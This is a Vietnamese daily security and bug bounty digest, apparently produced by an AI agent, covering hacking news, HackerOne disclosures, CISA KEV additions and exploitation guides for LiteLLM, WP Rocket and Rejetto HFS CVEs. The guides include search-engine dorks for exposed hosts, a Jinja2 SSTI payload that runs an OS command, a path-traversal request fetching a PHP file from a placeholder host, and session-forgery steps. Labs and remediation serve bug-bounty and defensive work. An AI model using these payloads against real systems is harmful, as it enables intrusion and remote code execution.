# 🛡️ BÁO CÁO TÌNH BÁO BẢO MẬT & BUG BOUNTY HÀNG NGÀY
**Ngày xuất bản**: 2026-12-17 | **Người thực hiện**: Antigravity Offensive Security Researcher Agent
**Trọng tâm**: Hacking News, AI Security, Bug Bounty Disclosures (H1/BC/YWH T12/2026), CISA KEV 16/12/2026 & Actionable CVEs (Nuclei Templates v10.5.4)

---

## ⚡ 1. TỔNG QUAN NHANH TRONG NGÀY (EXECUTIVE SUMMARY)

- 🚨 **Nuclei Templates `v10.5.4` bùng nổ loạt CVE Critical thực chiến**: ProjectDiscovery vừa phát hành bộ template mới nhất bao gồm các lỗ hổng RCE & Auth Bypass cực kỳ dễ tiếp cận như **LiteLLM `CVE-2026-37004`** (SSTI -> RCE không cần xác thực), **WP Rocket `CVE-2026-125812`** (Path Traversal -> RCE trên WordPress), **Rejetto HFS `CVE-2026-61500`** (giả mạo session qua PRNG yếu -> RCE) và **Citrix NetScaler `CVE-2026-19490`** (SAML nFactor Auth Bypass).
- 🔥 **CISA KEV cập nhật nóng ngày 16/12/2026**: Bổ sung **Vercel Next.js (`CVE-2025-29927`)**, **SAP NetWeaver (`CVE-2026-120017`)**, **Claris FileMaker Server (`CVE-2026-86934`)**, và bộ đôi **Veeam Service Provider Console (`CVE-2026-58072`, `CVE-2026-58073`)** vào danh mục đang bị khai thác ngoài thực tế.
- 🌐 **Cảnh báo hạ tầng Web & PHP (17/12/2026)**: Dự án PHP phát đi thông báo phát hành bản vá khẩn cấp cho các nhánh PHP 8.2–8.6 (mức độ lên tới Critical), trong khi chiến dịch **WebRTC Payment Card Skimmer** lợi dụng jsDelivr và Lowe's CDN để đánh cắp thẻ thanh toán qua kênh UDP/WebRTC.
- 🎯 **Bug Bounty Disclosures T12/2026**: HackerOne vừa công bố loạt báo cáo mới (`#4265852` curl HSTS UAF, `#4260460` XOAUTH2 CRLF Injection / HTTP Request Splitting, `#4228805` Revive Adserver SQLi và `#4235206` Reflected XSS), cùng các nghiên cứu mới về Agentic Pentesting từ Bugcrowd và YesWeHack.

---

## 🌐 2. TIN TỨC HACKING & OFFENSIVE SECURITY MỚI NHẤT

### 🔹 1. Tin Tặc Lạm Dụng CDN (jsDelivr & Lowe's) Để Triển Khai Skimmer Thanh Toán Qua WebRTC
- **Nguồn**: *The Hacker News* — [Xem bài viết gốc](https://thehackernews.com/2026/12/hackers-abuse-jsdelivr-and-lowes-cdns.html)
- **Tóm tắt sự kiện**: Các nhà nghiên cứu phát hiện chiến dịch đánh cắp dữ liệu thẻ thanh toán (Magecart / Digital Skimmer) sử dụng các mạng phân phối nội dung uy tín như jsDelivr để lưu trữ và phân phát JavaScript độc hại ngụy trang dưới vỏ bọc thư viện phổ biến (Vue, jQuery, Bootstrap) hoặc widget hỗ trợ khách hàng.
- **Kỹ thuật tấn công (TTPs)**: Thay vì gửi dữ liệu thẻ trộm được qua HTTP POST thông thường (dễ bị CSP/WAF chặn), payload thiết lập kênh dữ liệu **WebRTC (qua cổng UDP 40000)** để nhận lệnh điều khiển từ xa và tuồn dữ liệu nhạy cảm trực tiếp từ form thanh toán.
- **Bài học cho Bug Hunter & Red Team**: Khi kiểm tra Content Security Policy (CSP) trên các trang thanh toán, việc cho phép `cdn.jsdelivr.net` không giới hạn theo SRI (`integrity`) hoặc đường dẫn cụ thể là điểm yếu nghiêm trọng cho phép chèn script bên thứ ba mà không vi phạm CSP.

### 🔹 2. Cảnh Báo Bản Vá Bảo Mật Critical Cho PHP (17/12/2026)
- **Nguồn**: *The Hacker News* — [Xem bài viết gốc](https://thehackernews.com/2026/12/to-me-my-php-admins-get-ready-for.html)
- **Tóm tắt sự kiện**: Nhóm phát triển PHP thông báo phát hành bản cập nhật bảo mật khẩn cấp vào ngày **17/12/2026 (14:00 - 14:30 UTC)** cho toàn bộ các nhánh đang hỗ trợ từ **PHP 8.2 đến PHP 8.6**, xử lý các lỗ hổng có mức độ nghiêm trọng lên tới **Critical**. Đây cũng là bản vá bảo mật chính thức cuối cùng cho nhánh PHP 8.2 trước khi kết thúc vòng đời (EOL).
- **Kỹ thuật & Tác động**: Dù lỗ hổng Critical đòi hỏi cấu hình SAPI (như PHP-FPM) không mặc định, các quản trị viên và Bug Hunter cần rà soát ngay phiên bản PHP qua header `X-Powered-By` hoặc lỗi lộ thông tin cấu hình trên các mục tiêu cũ.

### 🔹 3. Tin Tặc Đánh Thuê Tấn Công Tổ Chức Tại UAE/Ả Rập Xê Út & Mã Độc Xóa UEFI 'RandReaper'
- **Nguồn**: *DarkReading* — [UAE/Saudi Hackers-for-Hire](https://www.darkreading.com/cyberattacks-data-breaches/uae-saudi-institutions-hackers-hire) | [RandReaper UEFI Wiper](https://www.darkreading.com/cyberattacks-data-breaches/randreaper-uefi-wiper-targets-israeli-security-ecosystem)
- **Tóm tắt sự kiện**: Các chiến dịch gián điệp thương mại nhắm vào khu vực Trung Đông gia tăng sử dụng dịch vụ hackers-for-hire, đồng thời giới phân tích ghi nhận mẫu mã độc phá hoại mới mang tên **RandReaper** nhắm trực tiếp vào tầng firmware **UEFI** nhằm vô hiệu hóa khả năng khởi động của hệ thống mục tiêu.

---

## 🤖 3. AI SECURITY & LLM VULNERABILITIES

### 🔹 1. Cô Lập Môi Trường Thực Thi Mã Cho AI Agent Với Fly Sprites (Datasette Agent)
- **Nguồn**: *Simon Willison AI Research* — [Xem bài viết](https://simonwillison.net/2026/Dec/15/fly-sprites-datasette-agent/)
- **Bản chất kỹ thuật**: Khi xây dựng các AI Agent có khả năng sinh và chạy mã (như `datasette-agent-sandbox`), rủi ro lớn nhất là **Indirect Prompt Injection** hoặc mô hình tự thực thi mã phá hoại hệ thống host. Nghiên cứu mới trình bày cách dùng **Fly Sprites** làm môi trường sandbox cô lập hoàn toàn quá trình thực thi code của LLM Agent (`datasette-agent-sandbox-sprites`).
- **Khuyến nghị an toàn**: Luôn tách biệt hoàn toàn tiến trình suy luận LLM và tiến trình thực thi code/tools vào container/microVM có giới hạn mạng (egress filtering), không cấp phát biến môi trường chứa API key vào sandbox.

### 🔹 2. Agentic Pentesting Trong Môi Trường Production: 6 Bài Học Thực Tế
- **Nguồn**: *Bugcrowd Blog* — [Xem bài viết](https://www.bugcrowd.com/blog/build-vs-buy-six-hard-lessons-from-agentic-pentesting-in-production/)
- **Nội dung chính**: Phân tích giới hạn và rủi ro khi triển khai các AI Agent tự động kiểm thử bảo mật trên hệ thống thật, bao gồm bài toán tránh làm gián đoạn dịch vụ (destructive testing), xử lý ngữ cảnh xác thực đa bước và phòng chống việc target trả về nội dung chứa **Prompt Injection ngược** nhằm đánh lừa AI scanner bỏ qua lỗ hổng.

---

## 🎯 4. BUG BOUNTY DISCLOSURES MỚI (HACKERONE, BUGCROWD, YESWEHACK)

### 📊 Bảng 10 Báo Cáo Công Khai Mới Nhất (Đợt Nạp Tháng 12/2026)

| Nền Tảng | Mã / Target | Tiêu Đề Báo Cáo | Loại Lỗ Hổng / Tác Động | Tiền Thưởng | Điểm Nhấn Kỹ Thuật | Link Báo Cáo |
| :--- | :--- | :--- | :--- | :---: | :--- | :---: |
| **HackerOne** | curl | heap-use-after-free in HSTS cache save via reentrant HSTS write callback | CWE-416: Use After Free | **Public** | Lỗi UAF khi callback ghi HSTS gọi lại luồng lưu cache | [Report #4265852](https://hackerone.com/reports/4265852) |
| **HackerOne** | curl | Quadratic-time parsing of an FTP PASV reply can stall curl | Algorithmic Complexity / DoS | **Public** | Phản hồi FTP PASV thiết kế đặc biệt gây kẹt CPU $O(n^2)$ | [Report #4260611](https://hackerone.com/reports/4260611) |
| **HackerOne** | curl | CRLF injection in the XOAUTH2 bearer token allows HTTP header injection and HTTP/1.1 request splitting | CRLF Injection / Request Splitting | **Public** | Chèn `\r\n` vào XOAUTH2 token gây tách request HTTP/1.1 | [Report #4260460](https://hackerone.com/reports/4260460) |
| **HackerOne** | curl | Set-Cookie whose first Domain attribute does not match is dropped whole, discarding matching later Domain | RFC 6265 Cookie Parsing Flaw | **Public** | Xử lý sai đa thuộc tính `Domain` trong `Set-Cookie` | [Report #4257154](https://hackerone.com/reports/4257154) |
| **HackerOne** | curl | Schannel: CURLSSLOPT_AUTO_CLIENT_CERT authenticates after cross-origin redirect via session cache | Auth / Session Cache Leak | **Public** | Rò rỉ client certificate khi redirect chéo origin qua cache | [Report #4247943](https://hackerone.com/reports/4247943) |
| **HackerOne** | curl | CVE-2026-125702: failed redirect another protocol upload UAF | CWE-416: Use After Free | **Public** | UAF khi redirect thất bại sang giao thức upload khác | [Report #4237284](https://hackerone.com/reports/4237284) |
| **HackerOne** | Revive Adserver | Reflected XSS through the ct0 delivery parameter | CWE-79: Reflected XSS | **Public** | Chưa lọc tham số `ct0` trong endpoint phân phát quảng cáo | [Report #4235206](https://hackerone.com/reports/4235206) |
| **HackerOne** | Revive Adserver | SQL injection via includebanner array keys in zone-include.php | CWE-89: SQL Injection | **Public** | Chèn SQL qua array keys `includebanner` tại `zone-include.php` | [Report #4228805](https://hackerone.com/reports/4228805) |
| **HackerOne** | curl | Multiple Vulnerabilities in curl/libcurl URL Parser (RFC3986 Compliance Issues) | URL Parser Differential | **Public** | Sai lệch phân tích cú pháp URL chuẩn RFC3986 | [Report #4227402](https://hackerone.com/reports/4227402) |
| **HackerOne** | curl | Use-after-free read of the CURLOPT_RESOLVE list after curl_easy_reset() | CWE-416: Use After Free | **Public** | Đọc vùng nhớ đã giải phóng của danh sách `CURLOPT_RESOLVE` | [Report #4224454](https://hackerone.com/reports/4224454) |
| **Bugcrowd** | Bugcrowd | From Crowdsourced To Preemptive & Agentic Pen Testing Lessons | Threat Intel / Agentic AI | **Research** | Chiến lược chuyển dịch sang săn lỗi chủ động kết hợp AI | [Bugcrowd Blog](https://www.bugcrowd.com/blog/from-crowdsourced-to-preemptive-the-next-chapter-for-bugcrowd) |
| **YesWeHack**| YesWeHack | YesWeHack Renews Singapore Gov Bug Bounty & Java4Shell Roundup | OffSec Roundup / Gov Scope | **Research** | Gia hạn chương trình Bug Bounty Chính phủ Singapore & tổng hợp Java4Shell | [YWH Blog](https://blog.yeswehack.com/news/yeswehack-renews-contract-singapore-government) |

### 🔍 Phân Tích Kỹ Thuật 2 Report Tiêu Biểu
1. **CRLF Injection trong XOAUTH2 Bearer Token — `curl` ([Report #4260460](https://hackerone.com/reports/4260460))**:
   - **Vấn đề cốt lõi**: Khi ứng dụng truyền chuỗi `XOAUTH2` bearer token lấy từ đầu vào người dùng hoặc dịch vụ bên thứ ba vào thư viện `libcurl`, hàm tạo header không kiểm tra ký tự xuống dòng `\r\n` (CRLF).
   - **Góc nhìn Bug Hunter**: Luôn thử chèn `%0d%0a` hoặc `\r\n` vào các tham số token/header OAuth trên các hệ thống backend dùng `curl` hoặc PHP cURL để kiểm tra khả năng tiêm HTTP Header hoặc tấn công **HTTP/1.1 Request Splitting / SSRF nội bộ**.
2. **SQL Injection Qua Array Keys trong `zone-include.php` — `Revive Adserver` ([Report #4228805](https://hackerone.com/reports/4228805))**:
   - **Vấn đề cốt lõi**: Lập trình viên PHP thường chỉ sanitize **giá trị (values)** của mảng tham số HTTP mà quên mất **khóa (keys)** của mảng (`includebanner[SQL_PAYLOAD]=1`), dẫn đến câu lệnh SQL bị nối trực tiếp tên key vào truy vấn.
   - **Góc nhìn Bug Hunter**: Với mọi ứng dụng PHP/Laravel/WordPress nhận tham số dạng mảng (`param[key]=val`), hãy thử fuzzing payload SQLi/XSS ngay bên trong phần `[key]`!

---

## 🛠️ 5. TOP ACTIONABLE CVES & BẢNG HƯỚNG DẪN SỬ DỤNG (CVE USAGE GUIDES)

*(Sàng lọc từ Nuclei Templates `v10.5.4`, CISA KEV và các lỗ hổng Critical có tính tiếp cận cao nhất ngày 17/12/2026)*

---

### 🔴 CVE 1: CVE-2026-37004 — LiteLLM Unauthenticated SSTI to Remote Code Execution (RCE)

#### 📌 1. Thông Tin Chung
| Chỉ Số | Giá Trị Chi Tiết |
| :--- | :--- |
| **CVE ID** | `CVE-2026-37004` |
| **Tên Lỗ Hổng** | BerriAI LiteLLM Server-Side Template Injection (SSTI) to RCE |
| **Điểm CVSS** | **9.8 CRITICAL** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **CWE** | `CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine` / `CWE-94` |
| **Phiên Bản Bị Ảnh Hưởng** | LiteLLM `<= 1.82.4` (một số bản vá mở rộng tới `< 1.83.7`) |
| **Phiên Bản Đã Vá** | LiteLLM `>= 1.83.7` |
| **Tình Trạng Vũ Khí Hóa** | **Đã có Nuclei Template** (`http/cves/2026/CVE-2026-37004.yaml`) & PoC công khai |

#### 🎯 2. Cơ Chế & Nguyên Nhân Gốc Rễ (Root Cause)
Endpoint `/prompts/test` trong LiteLLM sử dụng một đối tượng `jinja2.Environment` **chưa bật chế độ sandbox** để biên dịch và đánh giá nội dung trường `dotprompt_content` do client gửi lên. Vì không có bất kỳ cơ chế xác thực hoặc lọc cú pháp Jinja2 nào ở endpoint này, kẻ tấn công từ xa có thể leo thang qua cây đối tượng Python (`__init__.__globals__.__builtins__`) để gọi module `os`/`subprocess` và thực thi mã từ xa (RCE) với quyền của tiến trình LiteLLM.

#### 🧪 3. Môi Trường Thử Nghiệm An Toàn (Lab Setup)
```bash
docker run -d --name litellm-vuln-lab -p 4000:4000 ghcr.io/berriai/litellm:main-v1.82.4
```

#### 🔍 4. Nhận Diện & Trinh Sát (Discovery & Fingerprinting)
- **Shodan Dork**: `http.title:"LiteLLM" || http.html:"litellm" port:4000`
- **FOFA Dork**: `title="LiteLLM" || body="/prompts/test"`
- **Google Dork**: `inurl:4000 "LiteLLM" || inurl:"/swagger" "LiteLLM"`
- **Lệnh Quét Nuclei**:
  ```bash
  nuclei -t http/cves/2026/CVE-2026-37004.yaml -u http://target.local:4000 -v
  ```

#### ⚡ 5. Hướng Dẫn Khai Thác Từng Bước (Step-by-Step PoC Execution)
**Bước 1: Kiểm tra SSTI an toàn (`{{ 7 * 7 }}`) và RCE qua HTTP Request mẫu**:
```http
POST /prompts/test HTTP/1.1
Host: target.local:4000
Content-Type: application/json

{
  "dotprompt_content": "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}"
}
```

Hoặc chạy lệnh cURL một dòng:
```bash
curl -i -s -k -X POST "http://target.local:4000/prompts/test" \
  -H "Content-Type: application/json" \
  -d '{"dotprompt_content": "{{ 7 * 7 }}"}'
```

**Bước 2: Phân tích Payload**:
- `dotprompt_content`: Tham số đầu vào được đưa thẳng vào trình biên dịch Jinja2 không sandbox.
- `{{ 7 * 7 }}`: Oracle kiểm chứng SSTI không gây hại trước khi leo thang đọc biến môi trường hoặc thực thi lệnh qua `__builtins__.__import__('os').popen(...)`.

**Bước 3: Dấu hiệu nhận biết thành công (Success Oracle)**:
- HTTP Status `200 OK` trả về kết quả đã tính toán `49` (thay vì chuỗi gốc `{{ 7 * 7 }}`), hoặc đầu ra lệnh `uid=0(root) gid=0(root)` khi gọi hàm hệ thống.

#### 🛡️ 6. Biện Pháp Khắc Phục (Remediation)
- Nâng cấp LiteLLM lên phiên bản **`>= 1.83.7`**.
- **Workaround tạm thời**: Cô lập cổng quản trị LiteLLM (chỉ lắng nghe trên `127.0.0.1` hoặc mạng nội bộ tin cậy) và cấu hình Reverse Proxy (Nginx) chặn truy cập tới `/prompts/test` (`return 403;`).

---

### 🔴 CVE 2: CVE-2026-125812 — WP Rocket (WordPress) Unauthenticated Path Traversal to RCE

#### 📌 1. Thông Tin Chung
| Chỉ Số | Giá Trị Chi Tiết |
| :--- | :--- |
| **CVE ID** | `CVE-2026-125812` |
| **Tên Lỗ Hổng** | WP Media WP Rocket Path Traversal dẫn tới Arbitrary File Write / RCE |
| **Điểm CVSS** | **9.8 CRITICAL** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **CWE** | `CWE-22: Improper Limitation of a Pathname to a Restricted Directory` |
| **Phiên Bản Bị Ảnh Hưởng** | WP Rocket `3.15` – `3.24.1` (khi bật *LazyLoad for CSS background images* hoặc *Host Fonts Locally*) |
| **Phiên Bản Đã Vá** | WP Rocket `>= 3.24.2` |
| **Tình Trạng Vũ Khí Hóa** | **Đã có Nuclei Template** (`http/cves/2026/CVE-2026-125812.yaml`) & Đang bị botnet khai thác ngoài thực tế |

#### 🎯 2. Cơ Chế & Nguyên Nhân Gốc Rễ (Root Cause)
Plugin tối ưu hóa tốc độ phổ biến **WP Rocket** đăng ký hành động AJAX công khai `rocket_beacon` tại `/wp-admin/admin-ajax.php` để thu thập danh sách tài nguyên (ảnh nền CSS, font) từ trình duyệt người dùng. Khi xử lý các URL tài nguyên báo về, plugin thiếu bước chuẩn hóa đường dẫn và giới hạn phần mở rộng tệp, cho phép kẻ tấn công chèn chuỗi path traversal (`../`) để ép WordPress tải tệp `.php` độc hại từ máy chủ ngoài ghi trực tiếp vào thư mục web root.

#### 🧪 3. Môi Trường Thử Nghiệm An Toàn (Lab Setup)
```bash
docker run -d --name wp-rocket-lab -p 8080:80 wordpress:6.6-apache
# Cài đặt plugin WP Rocket phiên bản 3.24.1 và bật tùy chọn "Host Fonts Locally" trong phần cài đặt.
```

#### 🔍 4. Nhận Diện & Trinh Sát (Discovery & Fingerprinting)
- **Shodan Dork**: `http.html:"wp-content/plugins/wp-rocket" || http.html:"rocket_beacon"`
- **FOFA Dork**: `body="wp-content/plugins/wp-rocket" || body="wpr-beacon"`
- **Google Dork**: `inurl:"/wp-content/plugins/wp-rocket/"`
- **Lệnh Quét Nuclei**:
  ```bash
  nuclei -t http/cves/2026/CVE-2026-125812.yaml -u http://target.local:8080 -v
  ```

#### ⚡ 5. Hướng Dẫn Khai Thác Từng Bước (Step-by-Step PoC Execution)
**Bước 1: Gửi Request kiểm thử tới `admin-ajax.php`**:
```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target.local:8080
Content-Type: application/x-www-form-urlencoded

action=rocket_beacon&url=http://target.local:8080/&data[font_url]=http://INTERACTSH_URL/../../test.php
```

Hoặc kiểm tra nhanh bằng cURL (non-destructive beacon check):
```bash
curl -i -s -k -X POST "http://target.local:8080/wp-admin/admin-ajax.php" \
  -d "action=rocket_beacon" \
  -d "url=http://target.local:8080/"
```

**Bước 2: Phân tích Payload**:
- `action=rocket_beacon`: Kích hoạt handler công khai không yêu cầu nonce/quyền đăng nhập khi trang bật tính năng beacon/font.
- Chuỗi đường dẫn chứa `../`: Kiểm tra khả năng máy chủ thực hiện kết nối Out-Of-Band (OOB) về máy chủ kiểm thử để tải tài nguyên.

**Bước 3: Dấu hiệu nhận biết thành công (Success Oracle)**:
- Phản hồi JSON HTTP `200 OK` xác nhận action `rocket_beacon` đang kích hoạt (thay vì `0` hoặc `-1`), và nhận được kết nối HTTP/DNS callback tại Burp Collaborator / Interactsh.

#### 🛡️ 6. Biện Pháp Khắc Phục (Remediation)
- Cập nhật ngay **WP Rocket >= `3.24.2`**.
- **Workaround & Rà soát hậu kiểm**: Tắt cả hai tùy chọn *LazyLoad for CSS background images* và *Host Fonts Locally*. Vì bản vá không tự xóa các tệp đã bị ghi trước đó, quản trị viên bắt buộc phải quét thư mục `wp-content/` và access log để loại bỏ web shell tồn dư.

---

### 🔴 CVE 3: CVE-2026-61500 — Rejetto HFS Session Forgery via Predictable Signing Key (CISA KEV)

#### 📌 1. Thông Tin Chung
| Chỉ Số | Giá Trị Chi Tiết |
| :--- | :--- |
| **CVE ID** | `CVE-2026-61500` |
| **Tên Lỗ Hổng** | Rejetto HTTP File Server (HFS) Predictable PRNG Session Forgery to RCE |
| **Điểm CVSS** | **9.8 CRITICAL** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **CWE** | `CWE-330: Use of Insufficiently Random Values` / `CWE-287: Improper Authentication` |
| **Phiên Bản Bị Ảnh Hưởng** | Rejetto HFS `3.0.0` – `3.2.0` |
| **Phiên Bản Đã Vá** | Rejetto HFS `>= 3.2.1` |
| **Tình Trạng Vũ Khí Hóa** | **Đã có Nuclei Template** (`http/cves/2026/CVE-2026-61500.yaml`), **Public PoC GitHub** & **CISA KEV** |

#### 🎯 2. Cơ Chế & Nguyên Nhân Gốc Rễ (Root Cause)
Rejetto HFS thế hệ 3 (viết trên Node.js/Koa) sử dụng hàm `Math.random()` (thuật toán V8 XorShift128+, không an toàn mật mã) để sinh khóa bí mật ký session cookie, đồng thời vô tình tiết lộ các giá trị từ cùng bộ sinh `Math.random()` đó ra phản hồi trong bước bắt tay đăng nhập SRP (`/~/api/loginSrp1`). Kẻ tấn công chỉ cần gửi vài request chưa xác thực để thu thập chuỗi giá trị ngẫu nhiên rò rỉ, giải ngược trạng thái nội bộ PRNG nhằm khôi phục khóa ký cookie và giả mạo phiên đăng nhập Admin, sau đó lợi dụng tính năng `server_code` để thực thi mã tùy ý (RCE).

#### 🧪 3. Môi Trường Thử Nghiệm An Toàn (Lab Setup)
```bash
docker run -d --name rejetto-hfs-lab -p 8080:80 --rm node:20-alpine sh -c "npm install -g hfs@3.2.0 && hfs --port 80"
```

#### 🔍 4. Nhận Diện & Trinh Sát (Discovery & Fingerprinting)
- **Shodan Dork**: `http.title:"HFS" || product:"Rejetto HTTP File Server"`
- **FOFA Dork**: `app="Rejetto-HFS" || header="HFS"`
- **Google Dork**: `intitle:"HFS" "File Server" inurl:"/~/"`
- **Lệnh Quét Nuclei**:
  ```bash
  nuclei -t http/cves/2026/CVE-2026-61500.yaml -u http://target.local:8080 -v
  ```

#### ⚡ 5. Hướng Dẫn Khai Thác Từng Bước (Step-by-Step PoC Execution)
**Bước 1: Gửi Request khởi tạo phiên SRP để thu thập dữ liệu PRNG & kiểm tra phiên bản**:
```http
POST /~/api/loginSrp1 HTTP/1.1
Host: target.local:8080
Content-Type: application/json

{"username": "admin"}
```

Hoặc kiểm tra bằng cURL:
```bash
curl -i -s -k -X POST "http://target.local:8080/~/api/loginSrp1" \
  -H "Content-Type: application/json" \
  -d '{"username": "admin"}'
```

**Bước 2: Phân tích Payload**:
- Gửi các yêu cầu tới `/~/api/loginSrp1` không cần mật khẩu đúng để thu thập các tham số SRP ngẫu nhiên sinh bởi `Math.random()`.
- Khi khôi phục được trạng thái V8 PRNG bằng công cụ giải toán Z3/PRNG cracker và ký lại cookie `session` / `session.sig` với quyền admin, kẻ tấn công có thể gọi API cấu hình `server_code` để chạy lệnh JS trên máy chủ.

**Bước 3: Dấu hiệu nhận biết thành công (Success Oracle)**:
- Endpoint `/~/api/loginSrp1` trả về JSON chứa tham số SRP trên phiên bản `3.0.0 - 3.2.0` và khi gửi cookie giả mạo tới `/~/api/get_config` thu được HTTP `200 OK` thay vì `401 Unauthorized`.

#### 🛡️ 6. Biện Pháp Khắc Phục (Remediation)
- Nâng cấp Rejetto HFS lên phiên bản **`>= 3.2.1`** (sử dụng `crypto.randomBytes()` an toàn mật mã).
- **Workaround khẩn cấp**: Không mở giao diện quản trị HFS ra Internet công cộng; buộc truy cập qua VPN hoặc IP Whitelist.

---

## 📋 6. BUG HUNTER ACTION CHECKLIST HÔM NAY (17/12/2026)

- [ ] **Săn RCE trên AI Gateway (`CVE-2026-37004`)**: Dùng Shodan/FOFA tìm các máy chủ LiteLLM lộ cổng `4000` trong scope Wildcard và kiểm thử an toàn bằng payload `{{ 7 * 7 }}` tại `/prompts/test`.
- [ ] **Quét WordPress Caching (`CVE-2026-125812`)**: Cập nhật Nuclei Templates `v10.5.4` và chạy quét phát hiện các site WordPress dùng WP Rocket `3.15 - 3.24.1` có kích hoạt `rocket_beacon`.
- [ ] **Rà soát CISA KEV 16/12/2026 (`CVE-2025-29927`, `CVE-2026-61500`)**: Kiểm tra các ứng dụng Next.js có dấu hiệu bỏ qua middleware xác thực và các máy chủ Rejetto HFS 3.x mở public.
- [ ] **Kiểm thử Edge Gateway (`CVE-2026-19490`)**: Xác định các cổng Citrix NetScaler Gateway bật SAML nFactor trong scope doanh nghiệp lớn và kiểm tra build version.
- [ ] **Fuzzing Array Keys & CRLF OAuth**: Áp dụng kỹ thuật từ 2 báo cáo HackerOne tuần này (`#4228805` fuzz key của mảng PHP và `#4260460` chèn `\r\n` vào OAuth/Bearer Token).

---
*Báo cáo được tổng hợp và kiểm chứng thực chiến bởi Antigravity Daily Security Digest Skill (17/12/2026).*
